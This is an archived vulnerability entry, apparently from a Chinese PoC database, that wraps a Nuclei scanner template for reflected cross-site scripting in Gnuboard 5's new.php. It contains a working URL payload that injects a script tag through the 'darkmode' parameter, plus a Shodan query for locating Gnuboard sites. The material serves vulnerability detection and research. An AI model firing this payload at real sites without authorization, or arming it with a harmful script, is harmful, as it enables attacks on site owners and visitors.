---
title: 'gnuboard5-xss: Gnuboard 5 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: gnuboard
product: Gnuboard 5
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gnuboard/gnuboard5-xss.yaml
biupoc_url: https://poc.biu.life/ti/QeR6IzHn_2u8PDY-4ee4ThhXrtyZ8HlcsVl_OwGC7YDkNDDPTbuV1xHJr1Zs4r5re4cDVYvnLOL_9UJCYYWcw0Cs
references:
- https://security.snyk.io/vuln/SNYK-PYTHON-GNUBOARD-6828785
- https://github.com/advisories/GHSA-q4rc-8r6m-mw3q
- https://huntr.com/bounties/25775287-88cd-4f00-b978-692d627dff04
- https://scanrepeat.com/vulnerability-database/gnuboard-cross-site-scripting
- https://github.com/gnuboard/gnuboard5/issues/43
- https://app.opencve.io/cve/?product=gnuboard&vendor=sir
- https://github.com/advisories/GHSA-m5jm-xq2c-v8cc
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=75&id=4748
- https://gist.github.com/c8c51f0653701a20bcaa17da5f86c932
- https://sir.kr/boards/g6_issues/38
---

# gnuboard5-xss: Gnuboard 5 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QeR6IzHn_2u8PDY-4ee4ThhXrtyZ8HlcsVl_OwGC7YDkNDDPTbuV1xHJr1Zs4r5re4cDVYvnLOL_9UJCYYWcw0Cs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Gnuboard 5
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Gnuboard 5 contains a cross-site scripting vulnerability via the clean_xss_tags() function called in new.php.

## PoC

```yaml
id: gnuboard5-xss

info:
  name: Gnuboard 5 - Cross-Site Scripting
  author: arafatansari
  severity: medium
  description: |
    Gnuboard 5 contains a cross-site scripting vulnerability via the clean_xss_tags() function called in new.php.
  reference:
    - https://huntr.dev/bounties/ad2a9b32-fe6c-43e9-9b05-2c77c58dde6a/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
    cpe: cpe:2.3:a:gnuboard:gnuboard5:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"gnuboard5"
    product: gnuboard5
    vendor: gnuboard
  tags: xss,gnuboard,gnuboard5,huntr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/bbs/new.php?darkmode=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'header\"><script>alert(document.domain)</script>.css?'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a004630440220216406cd3ab5af5d71e0b34014774c4b4230fe6c19b19ed0f0e69d88dca7e213022059ed248568d7f5a36f1562111f4de18371baae046bef17463bbb067bf39b29c0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gnuboard5-xss-gnuboard-5-cross-site-scripting.yaml`](../../pocs/2025/2025_gnuboard5-xss-gnuboard-5-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gnuboard/gnuboard5-xss.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-GNUBOARD-6828785
- https://github.com/advisories/GHSA-q4rc-8r6m-mw3q
- https://huntr.com/bounties/25775287-88cd-4f00-b978-692d627dff04
- https://scanrepeat.com/vulnerability-database/gnuboard-cross-site-scripting
- https://github.com/gnuboard/gnuboard5/issues/43
- https://app.opencve.io/cve/?product=gnuboard&vendor=sir
- https://github.com/advisories/GHSA-m5jm-xq2c-v8cc
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=75&id=4748
- https://gist.github.com/c8c51f0653701a20bcaa17da5f86c932
- https://sir.kr/boards/g6_issues/38
